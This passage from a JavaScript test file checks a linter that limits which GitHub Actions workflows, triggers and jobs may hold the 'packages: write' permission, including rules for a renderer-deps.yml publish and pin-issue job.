	assert.match(packagesWriteProblems('.github/workflows/ci.yml', publisher()).join('\n'), /packages: write outside renderer-deps\.yml/);
	assert.match(checkWorkflow('.github/workflows/ci.yml', publisher()).map((f) => `${f.rule}: ${f.message}`).join('\n'), /packages: packages: write outside/);
	assert.match(packagesWriteProblems('.github/workflows/ci.yml', good.replace('    environment: production\n    permissions:\n', '    environment: production\n    permissions:\n      packages: write\n')).join('\n'), /outside renderer-deps\.yml/);
	assert.match(packagesWriteProblems(file, publisher({ cond: '    if: always()' })).join('\n'), /job publish grants packages: write without/);
	assert.match(packagesWriteProblems(file, publisher({ cond: "    if: github.ref == 'refs/heads/main' || github.event_name == 'pull_request'" })).join('\n'), /job publish grants packages: write without/);
	assert.match(packagesWriteProblems(file, publisher({ on: '  push:\n  pull_request:' })).join('\n'), /push and workflow_dispatch only, not pull_request/);
	assert.match(packagesWriteProblems(file, publisher({ on: '  pull_request_target:\n    types: [opened]' })).join('\n'), /not pull_request_target/);
	assert.match(packagesWriteProblems(file, publisher({ top: '\n  packages: write' })).join('\n'), /top-level permissions grant packages: write/);
	// The token that pushes the image writes nothing else; a second job may hold issues: write.
	assert.match(packagesWriteProblems(file, publisher().replace('      packages: write\n', '      packages: write\n      issues: write\n')).join('\n'), /job publish grants packages: write together with issues: write/);
	assert.deepEqual(packagesWriteProblems(file, `${publisher()}  pin-issue:\n    needs: publish\n    if: always() && github.ref == 'refs/heads/main'\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n      issues: write\n    steps:\n      - run: echo hi\n`), []);
});

test("the repo's renderer-deps.yml is the only workflow that may push a package", () => {
	const dir = new URL('../../.github/workflows/', import.meta.url);
	for (const f of readdirSync(dir).filter((n) => /\.ya?ml$/.test(n))) {
		assert.deepEqual(packagesWriteProblems(`.github/workflows/${f}`, readFileSync(new URL(f, dir), 'utf8')), [], f);
	}
	assert.match(readFileSync(new URL('renderer-deps.yml', dir), 'utf8'), /^ {6}packages: write$/m);
});

test("renderer-deps.yml's pin-issue job: main only, after publish whatever its result, issues: write and no packages scope", () => {
	const text = readFileSync(new URL('../../.github/workflows/renderer-deps.yml', import.meta.url), 'utf8');
	const at = text.indexOf('\n  pin-issue:\n');
	assert.ok(at > 0, 'the pin-issue job exists');
	const job = text.slice(at);
	assert.match(job, /^ {4}needs: publish$/m);
	assert.match(job, /^ {4}if: always\(\) && github\.ref == 'refs\/heads\/main'$/m);
	assert.match(job, /^ {4}permissions:\n {6}contents: read\n {6}issues: write\n {4}steps:$/m);
	assert.doesNotMatch(job, /packages:|id-token:|docker login/);
	// Values reach the script through env:, and its run: line expands nothing.
	assert.match(job, /^ {8}run: node scripts\/ci\/renderer_deps_pin_issue\.mjs$/m);
	assert.match(job, /^ {10}PUBLISH_DIGEST: \$\{\{ needs\.publish\.outputs\.digest \}\}$/m);
	assert.match(text.slice(0, at), /^ {6}digest: \$\{\{ steps\.push\.outputs\.digest \}\}$/m);
});
